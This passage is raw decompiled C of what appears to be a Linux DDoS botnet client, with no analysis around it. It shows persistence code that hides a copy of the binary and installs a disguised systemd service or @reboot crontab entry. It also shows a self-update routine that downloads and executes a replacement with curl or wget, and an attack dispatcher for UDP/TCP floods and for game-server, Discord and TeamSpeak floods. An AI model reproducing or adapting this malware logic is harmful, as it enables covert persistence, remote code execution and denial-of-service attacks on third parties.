      *(char *)(param_1 + lVar1) =
           *(char *)(param_3 + (ulong)((uint)lVar1 & 0x1f)) + (char)lVar1 ^
           *(char *)(param_1 + lVar1) + (char)lVar1 * -3;
      lVar1 = lVar1 + 1;
    } while (param_2 != lVar1);
  }
  chacha20_encrypt_stream(param_1,param_2,param_3,param_4,1);
  return;
}

// Function: install_persistence @ 00103fc0

void install_persistence(void)

{
  bool bVar1;
  int iVar2;
  __uid_t _Var3;
  ssize_t sVar4;
  FILE *pFVar5;
  char *pcVar6;
  FILE *__s;
  size_t __n;
  long in_FS_OFFSET;
  char acStack_eb8 [512];
  char local_cb8 [1024];
  char local_8b8 [1024];
  char local_4b8 [1160];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  sVar4 = readlink("/proc/self/exe",local_cb8,0x3ff);
  if (-1 < sVar4) {
    local_cb8[sVar4] = '\0';
    mkdir("/usr/local/lib/.sys-cache",0x1ed);
    snprintf(local_4b8,0x47e,"%s/system-net-d","/usr/local/lib/.sys-cache");
    iVar2 = strcmp(local_cb8,local_4b8);
    if (iVar2 != 0) {
      pFVar5 = fopen(local_cb8,"rb");
      __s = fopen(local_4b8,"wb");
      if ((pFVar5 != (FILE *)0x0) && (__s != (FILE *)0x0)) {
        while (__n = fread_unlocked(local_8b8,1,0x400,pFVar5), __n != 0) {
          fwrite(local_8b8,1,__n,__s);
        }
        fclose(pFVar5);
        fclose(__s);
        chmod(local_4b8,0x1ed);
      }
    }
    _Var3 = getuid();
    if (_Var3 == 0) {
      pFVar5 = fopen("/etc/systemd/system/system-net-d.service","w");
      if (pFVar5 != (FILE *)0x0) {
        fprintf(pFVar5,
                "[Unit]\nDescription=System Network Cache Daemon\nAfter=network.target\n\n[Service]\nExecStart=%s\nRestart=always\nRestartSec=5\n\n[Install]\nWantedBy=multi-user.target\n"
                ,local_4b8);
        fclose(pFVar5);
        system("systemctl daemon-reload >/dev/null 2>&1");
        system("systemctl enable system-net-d.service >/dev/null 2>&1");
        system("systemctl start system-net-d.service >/dev/null 2>&1");
      }
    }
    else {
      bVar1 = false;
      snprintf(acStack_eb8,0x200,"@reboot %s >/dev/null 2>&1\n",local_4b8);
      pFVar5 = popen("crontab -l 2>/dev/null","r");
      if (pFVar5 != (FILE *)0x0) {
        while (pcVar6 = fgets_unlocked(local_8b8,0x200,pFVar5), pcVar6 != (char *)0x0) {
          pcVar6 = strstr(local_8b8,local_4b8);
          bVar1 = (bool)(bVar1 | pcVar6 != (char *)0x0);
        }
        pclose(pFVar5);
        if (bVar1) goto LAB_00104100;
      }
      snprintf(local_8b8,0x400,"(crontab -l 2>/dev/null; echo \"%s\") | crontab -",acStack_eb8);
      system(local_8b8);
    }
  }
LAB_00104100:
  if (local_30 != *(long *)(in_FS_OFFSET + 0x28)) {
    __stack_chk_fail();
  }
  return;
}

// Function: handle_update @ 00104270

void handle_update(undefined8 param_1)

{
  int iVar1;
  ssize_t sVar2;
  long in_FS_OFFSET;
  char local_c28 [1024];
  char local_828 [2056];
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  sVar2 = readlink("/proc/self/exe",local_c28,0x3ff);
  if (-1 < sVar2) {
    local_c28[sVar2] = '\0';
    snprintf(local_828,0x800,"curl -s -o %s %s || wget -q -O %s %s",local_c28,param_1,local_c28,
             param_1);
    iVar1 = system(local_828);
    if (iVar1 == 0) {
      chmod(local_c28,0x1ed);
      execl(local_c28,local_c28,0);
    }
  }
  if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  __stack_chk_fail();
}

// Function: start_attack @ 00104340

void start_attack(undefined4 param_1,char *param_2,char *param_3,undefined2 param_4,
                 undefined4 param_5)

{
  undefined8 uVar1;
  int iVar2;
  undefined8 *__arg;
  pthread_t *__newthread;
  pthread_t *ppVar3;
  code *__start_routine;
  
  pthread_mutex_lock((pthread_mutex_t *)attack_lock);
  attack_running = 0;
  current_attack_id = param_1;
  pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
  usleep(50000);
  active_job._0_4_ = param_1;
  strncpy(active_job + 4,param_2,0x1f);
  strncpy(active_job + 0x24,param_3,0x7f);
  active_job._164_2_ = param_4;
  active_job._168_4_ = param_5;
  pthread_mutex_lock((pthread_mutex_t *)attack_lock);
  attack_running = 1;
  pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
  iVar2 = strcmp(param_2,"fivem");
  if (iVar2 == 0) {
    __start_routine = fivem_flood_thread;
  }
  else {
    iVar2 = strcmp(param_2,"udp");
    if (iVar2 == 0) {
      __start_routine = udp_flood_thread;
    }
    else {
      iVar2 = strcmp(param_2,"udpbypass");
      if (iVar2 == 0) {
        __start_routine = udpbypass_thread;
      }
      else {
        iVar2 = strcmp(param_2,"tcp");
        if (iVar2 == 0) {
          __start_routine = tcp_flood_thread;
        }
        else {
          iVar2 = strcmp(param_2,"tcpbypass");
          if (iVar2 == 0) {
            __start_routine = tcpbypass_thread;
          }
          else {
            iVar2 = strcmp(param_2,"priv-flood");
            if (iVar2 == 0) {
              __start_routine = priv_flood_thread;
            }
            else {
              iVar2 = strcmp(param_2,"pps-flood");
              if (iVar2 == 0) {
                __start_routine = pps_flood_thread;
              }
              else {
                iVar2 = strcmp(param_2,"roblox");
                if (iVar2 == 0) {
                  __start_routine = roblox_flood_thread;
                }
                else {
                  iVar2 = strcmp(param_2,"fortnite");
                  if (iVar2 == 0) {
                    __start_routine = fortnite_flood_thread;
                  }
                  else {
                    iVar2 = strcmp(param_2,"discord");
                    if (iVar2 == 0) {
                      __start_routine = discord_flood_thread;
                    }
                    else {
                      iVar2 = strcmp(param_2,"ts3");
                      if (iVar2 == 0) {
                        __start_routine = ts3_flood_thread;
                      }
                      else {
                        iVar2 = strcmp(param_2,"raknet");
                        if (iVar2 == 0) {
                          __start_routine = raknet_flood_thread;
                        }
                        else {
                          iVar2 = strcmp(param_2,"rust");
                          if (iVar2 == 0) {
                            __start_routine = rust_flood_thread;
                          }
                          else {
                            iVar2 = strcmp(param_2,"mix-flood");
                            if (iVar2 != 0) {
                              return;
                            }
                            __start_routine = mix_flood_thread;
                          }
                        }
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
  __newthread = (pthread_t *)worker_threads;
  do {
    __arg = (undefined8 *)malloc(0xac);
    uVar1 = active_job._8_8_;
    ppVar3 = __newthread + 1;
    *__arg = CONCAT44(active_job._4_4_,active_job._0_4_);
    __arg[1] = uVar1;
    uVar1 = active_job._24_8_;
    __arg[2] = active_job._16_8_;
    __arg[3] = uVar1;
    uVar1 = active_job._40_8_;
    __arg[4] = active_job._32_8_;
    __arg[5] = uVar1;
    uVar1 = active_job._56_8_;
    __arg[6] = active_job._48_8_;
    __arg[7] = uVar1;
    uVar1 = active_job._72_8_;
    __arg[8] = active_job._64_8_;
    __arg[9] = uVar1;
    uVar1 = active_job._88_8_;
    __arg[10] = active_job._80_8_;
    __arg[0xb] = uVar1;
    uVar1 = active_job._104_8_;
    __arg[0xc] = active_job._96_8_;
    __arg[0xd] = uVar1;
    uVar1 = active_job._120_8_;
    __arg[0xe] = active_job._112_8_;
    __arg[0xf] = uVar1;
    uVar1 = active_job._136_8_;
    __arg[0x10] = active_job._128_8_;
    __arg[0x11] = uVar1;
    uVar1 = CONCAT44(active_job._156_4_,active_job._152_4_);
    __arg[0x12] = active_job._144_8_;
    __arg[0x13] = uVar1;
    uVar1 = CONCAT44(active_job._168_4_,CONCAT22(active_job._166_2_,active_job._164_2_));
    *(ulong *)((long)__arg + 0x9c) = CONCAT44(active_job._160_4_,active_job._156_4_);
    *(undefined8 *)((long)__arg + 0xa4) = uVar1;
    pthread_create(__newthread,(pthread_attr_t *)0x0,__start_routine,__arg);
    __newthread = ppVar3;
  } while (ppVar3 != (pthread_t *)attack_lock);
  return;
}

// Function: stop_attack @ 00104690

void stop_attack(void)

{
  pthread_mutex_lock((pthread_mutex_t *)attack_lock);
  attack_running = 0;
  pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
  return;
}

// Function: dummy @ 001046c0

void dummy(void)

{
  return;
}

// Function: dummy1 @ 001046d0

void dummy1(void)

{
  return;
}

// Function: __init_libc @ 001046e0

void __init_libc(long *param_1,char *param_2)

{
  char cVar1;
  long lVar2;
  ulong *puVar3;
  char *pcVar4;
  long lVar5;
  ulong uVar6;
  byte *pbVar7;
  byte local_158 [6];
  byte abStack_152 [26];
  ulong local_138 [31];
  char *local_40;
  long local_38;
  
  pbVar7 = local_158;
  puVar3 = local_138;
  for (lVar5 = 0x26; lVar5 != 0; lVar5 = lVar5 + -1) {
    *puVar3 = 0;
    puVar3 = puVar3 + 1;
  }
  if (*param_1 == 0) {
    lVar5 = 8;
  }
  else {
    lVar5 = 0;
    do {
      lVar2 = lVar5;
      lVar5 = lVar2 + 1;
    } while (param_1[lVar5] != 0);
    lVar5 = lVar2 * 8 + 0x10;
  }
  DAT_00118508 = (ulong *)(lVar5 + (long)param_1);
  uVar6 = *DAT_00118508;
  puVar3 = DAT_00118508 + 1;
  if (uVar6 == 0) {
    __hwcap = 0;
    local_138[6] = 0;
  }
  else {
    do {
      if (uVar6 < 0x26) {
        local_138[uVar6] = *puVar3;
      }
      uVar6 = puVar3[1];
      puVar3 = puVar3 + 2;
    } while (uVar6 != 0);
    __hwcap = local_138[0x10];
    if (local_38 != 0) {
      __sysinfo = local_38;
    }
  }
  if ((param_2 == (char *)0x0) && (param_2 = local_40, local_40 == (char *)0x0)) {
    program_invocation_name = "";
    program_invocation_short_name = "";
  }
  else {
    cVar1 = *param_2;
    pcVar4 = param_2;
    program_invocation_short_name = param_2;
    while (program_invocation_name = param_2, cVar1 != '\0') {
      pcVar4 = pcVar4 + 1;
      if (cVar1 == '/') {
        program_invocation_short_name = pcVar4;
      }
      cVar1 = *pcVar4;
    }
  }
  _DAT_00118530 = local_138[6];
  environ = param_1;
  static_init_tls(local_138);
  __init_ssp(local_138[0x19]);
  if (((local_138[0xb] != local_138[0xc]) || (local_138[0xd] != local_138[0xe])) ||
     (local_138[0x17] != 0)) {
    abStack_152[10] = 2;
    abStack_152[0xb] = 0;
    abStack_152[0xc] = 0;
    abStack_152[0xd] = 0;
    abStack_152[0xe] = 0;
    abStack_152[0xf] = 0;
    abStack_152[0x10] = 0;
    abStack_152[0x11] = 0;
    syscall();
    do {
      if ((pbVar7[6] & 0x20) != 0) {
        syscall();
      }
      pbVar7 = pbVar7 + 8;
    } while (pbVar7 != abStack_152 + 0x12);
    DAT_00118502 = 1;
  }
  return;
}

// Function: libc_start_init @ 00104900

void libc_start_init(EVP_PKEY_CTX *param_1)

{
  undefined **ppuVar1;
  
  _DT_INIT(param_1);
  ppuVar1 = &__frame_dummy_init_array_entry;
  do {
    (*(code *)*ppuVar1)();
    ppuVar1 = ppuVar1 + 1;
  } while (ppuVar1 < &__do_global_dtors_aux_fini_array_entry);
  return;
}

// Function: libc_start_main_stage2 @ 00104940

void libc_start_main_stage2(code *param_1,int param_2,long param_3)

{
  int __status;
  
  libc_start_init();
  __status = (*param_1)(param_2,param_3,param_3 + 8 + (long)param_2 * 8);
  exit(__status);
}

